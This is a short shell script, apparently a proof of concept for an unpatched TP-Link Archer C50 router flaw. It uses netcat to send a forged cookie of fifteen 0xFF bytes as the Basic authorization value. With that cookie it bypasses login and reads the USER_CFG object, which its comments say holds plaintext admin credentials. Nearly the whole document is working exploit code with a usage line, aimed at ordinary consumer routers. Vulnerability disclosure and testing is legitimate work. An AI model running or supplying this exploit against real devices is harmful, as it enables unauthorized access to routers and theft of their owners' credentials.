#!/bin/sh
# CVE-TBD - TP-Link Archer C50 V2_160801 unauthenticated credential disclosure
# The credential cache slot 0 is initialized to 15 bytes of 0xFF at httpd startup
# and is never overwritten; sending those bytes as the Basic cookie value
# authenticates the request as a valid user.
#
# Usage: ./poc.sh <router-ip> [port]
# Requires: nc (netcat)
#
# The script is read-only: it requests /cgi/info and the USER_CFG object.

HOST="$1"
PORT="${2:-80}"

if [ -z "$HOST" ]; then
    echo "usage: $0 <router-ip> [port]" >&2
    exit 1
fi

BODY='[USER_CFG#0,0,0,0,0,0#0,0,0,0,0,0]0,0'
CL=$(printf '%s\r\n' "$BODY" | wc -c | tr -d ' ')

echo "=== [1] GET /cgi/info with the 0xFF sentinel cookie ==="
{
    printf 'GET /cgi/info HTTP/1.0\r\n'
    printf 'Host: %s\r\n' "$HOST"
    printf 'Referer: http://%s/\r\n' "$HOST"
    printf 'Cookie: Authorization=Basic '
    printf '\377\377\377\377\377\377\377\377\377\377\377\377\377\377\377'
    printf '\r\nConnection: close\r\n\r\n'
} | nc -w 5 "$HOST" "$PORT"

echo
echo "=== [2] POST /cgi?1 reading USER_CFG (plaintext admin credentials) ==="
{
    printf 'POST /cgi?1 HTTP/1.0\r\n'
    printf 'Host: %s\r\n' "$HOST"
    printf 'Referer: http://%s/\r\n' "$HOST"
    printf 'Cookie: Authorization=Basic '
    printf '\377\377\377\377\377\377\377\377\377\377\377\377\377\377\377'
    printf '\r\nContent-Length: %s\r\nConnection: close\r\n\r\n' "$CL"
    printf '%s\r\n' "$BODY"
} | nc -w 5 "$HOST" "$PORT"
